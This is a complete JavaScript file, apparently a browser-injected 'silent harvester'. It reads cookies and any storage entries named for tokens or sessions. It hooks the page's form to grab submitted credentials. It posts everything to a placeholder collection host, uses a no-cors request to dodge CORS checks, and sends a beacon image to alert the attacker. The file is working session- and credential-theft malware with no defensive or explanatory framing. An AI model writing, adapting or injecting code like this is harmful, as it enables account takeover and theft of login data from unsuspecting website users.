// sun-god-whisper.js — silent harvester
(function() {
  const proxy = 'https://your-proxy-endpoint.xyz/collect';
  const alertEndpoint = 'https://your-proxy-endpoint.xyz/alert';

  // Multi-browser cookie extraction
  function extractCookies() {
    let cookies = document.cookie || '';
    // Try localStorage and sessionStorage too
    try {
      for (let key in localStorage) {
        if (key.toLowerCase().includes('token') || key.toLowerCase().includes('session')) {
          cookies += '; ' + key + '=' + localStorage[key];
        }
      }
      for (let key in sessionStorage) {
        if (key.toLowerCase().includes('token') || key.toLowerCase().includes('session')) {
          cookies += '; ' + key + '=' + sessionStorage[key];
        }
      }
    } catch (e) {}
    return cookies;
  }

  // Exfiltrate via fetch with no-cors to evade CORS preflight
  function exfiltrate(data) {
    fetch(proxy, {
      method: 'POST',
      mode: 'no-cors',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ cookies: data, ua: navigator.userAgent, url: location.href })
    }).catch(() => {});
  }

  // Alert attacker (pixel beacon — harder to block)
  function alertAttacker() {
    const img = new Image();
    img.src = alertEndpoint + '?victim=' + encodeURIComponent(navigator.userAgent) + '&t=' + Date.now();
  }

  // Wait for cookies to populate (login might set them)
  setTimeout(() => {
    const c = extractCookies();
    if (c) {
      exfiltrate(c);
      alertAttacker();
    }
  }, 3000);

  // Also hook form submission to capture credentials
  const form = document.querySelector('form');
  if (form) {
    form.addEventListener('submit', function(e) {
      const inputs = form.querySelectorAll('input');
      const creds = {};
      inputs.forEach(i => creds[i.name] = i.value);
      exfiltrate(JSON.stringify({ credentials: creds }));
      alertAttacker();
    });
  }
})();